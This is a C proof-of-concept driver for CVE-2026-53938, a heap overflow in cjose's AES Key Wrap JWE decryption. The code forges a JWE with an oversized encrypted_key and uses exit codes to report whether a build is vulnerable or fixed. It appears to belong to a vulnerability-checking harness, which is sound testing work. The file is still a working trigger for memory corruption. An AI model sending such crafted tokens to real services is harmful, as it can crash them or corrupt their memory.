/*
 * PoC driver for CVE-2026-53938 — cjose AES Key Wrap heap overflow.
 *
 * _cjose_jwe_decrypt_ek_aes_kw() passes the attacker-controlled
 * encrypted_key length directly to AES_unwrap_key() without first checking
 * that it equals (cek_len + 8).  With a 1024-byte oversized blob,
 * AES_unwrap_key() writes 1016 bytes into a 16-byte jwe->cek heap buffer.
 *
 * Compile with -fsanitize=address so AddressSanitizer catches the overflow.
 *
 * Exit codes (do not renumber — poc.py depends on these):
 *   0  -- CLEAN: length check rejected the oversized key gracefully (fix present)
 *   1  -- automatically set by ASAN when heap overflow is detected (vulnerable)
 *   2  -- harness setup error (JWK/JWE create failed — not a vulnerability signal)
 *   3  -- unexpected: decrypt succeeded or returned the wrong error code
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <cjose/cjose.h>

#define JWK_A128KW \
    "{\"kty\":\"oct\",\"k\":\"GawgguFyGrWKav7AX4VKUg\",\"alg\":\"A128KW\"}"

int main(void)
{
    cjose_err err;

    /* import AES-128 symmetric key */
    cjose_jwk_t *jwk = cjose_jwk_import(JWK_A128KW, strlen(JWK_A128KW), &err);
    if (!jwk) {
        fprintf(stderr, "jwk_import failed: %s\n", err.message);
        return 2;
    }

    /* build a valid JWE header (A128KW + A128CBC-HS256) */
    cjose_header_t *hdr = cjose_header_new(&err);
    if (!hdr) { return 2; }
    if (!cjose_header_set(hdr, CJOSE_HDR_ALG, CJOSE_HDR_ALG_A128KW, &err) ||
        !cjose_header_set(hdr, CJOSE_HDR_ENC, CJOSE_HDR_ENC_A128CBC_HS256, &err)) {
        fprintf(stderr, "header_set failed: %s\n", err.message);
        return 2;
    }

    /* encrypt a short plaintext to get a legitimate compact JWE */
    const char *plain = "CVE-2026-53938 PoC";
    cjose_jwe_t *jwe = cjose_jwe_encrypt(jwk, hdr, (const uint8_t *)plain,
                                          strlen(plain), &err);
    if (!jwe) {
        fprintf(stderr, "encrypt failed: %s\n", err.message);
        return 2;
    }

    char *compact = cjose_jwe_export(jwe, &err);
    if (!compact) {
        fprintf(stderr, "export failed: %s\n", err.message);
        return 2;
    }

    /* locate encrypted_key segment boundaries (between 1st and 2nd dot) */
    char *first_dot  = strchr(compact, '.');
    char *second_dot = first_dot ? strchr(first_dot + 1, '.') : NULL;
    if (!first_dot || !second_dot) {
        fprintf(stderr, "unexpected compact JWE format\n");
        return 2;
    }

    /* craft oversized encrypted_key: 1024 raw bytes of 0x41 */
    uint8_t oversized[1024];
    memset(oversized, 0x41, sizeof(oversized));
    char   *ovk_b64u     = NULL;
    size_t  ovk_b64u_len = 0;
    if (!cjose_base64url_encode(oversized, sizeof(oversized),
                                &ovk_b64u, &ovk_b64u_len, &err)) {
        fprintf(stderr, "base64url_encode failed: %s\n", err.message);
        return 2;
    }

    /* reassemble: <header>.<oversized_ek><second_dot…rest> */
    size_t header_len = (size_t)(first_dot - compact);
    const char *tail  = second_dot;          /* includes the leading '.' */
    size_t tail_len   = strlen(tail);
    size_t total      = header_len + 1 + ovk_b64u_len + tail_len;
    char  *tampered   = malloc(total + 1);
    if (!tampered) { return 2; }
    memcpy(tampered,                           compact,   header_len);
    tampered[header_len] = '.';
    memcpy(tampered + header_len + 1,          ovk_b64u, ovk_b64u_len);
    memcpy(tampered + header_len + 1 + ovk_b64u_len, tail, tail_len);
    tampered[total] = '\0';

    /* import must succeed — parsing an oversized segment is legal */
    cjose_jwe_t *jwe_bad = cjose_jwe_import(tampered, total, &err);
    if (!jwe_bad) {
        fprintf(stderr, "import of tampered JWE failed: %s\n", err.message);
        return 2;
    }

    /*
     * TRIGGER: on the vulnerable version, AES_unwrap_key() copies 1016 bytes
     * of attacker data into jwe->cek (allocated as 16 bytes).  ASAN detects
     * the write past the buffer end and calls abort() → process exits with
     * code 1 (ASAN default) or is killed by SIGABRT before we reach the
     * lines below.
     *
     * On the fixed version, the length check fires and returns NULL +
     * CJOSE_ERR_INVALID_ARG before AES_unwrap_key() is ever called.
     */
    size_t   plain_len = 0;
    uint8_t *decrypted = cjose_jwe_decrypt(jwe_bad, jwk, &plain_len, &err);

    if (decrypted == NULL && err.code == CJOSE_ERR_INVALID_ARG) {
        printf("CLEAN: decrypt rejected oversized key with INVALID_ARG\n");
        return 0;
    }
    if (decrypted != NULL) {
        printf("UNEXPECTED: decrypt succeeded on oversized key\n");
        free(decrypted);
        return 3;
    }
    printf("UNEXPECTED: wrong error code %d: %s\n", err.code, err.message);
    return 3;
}
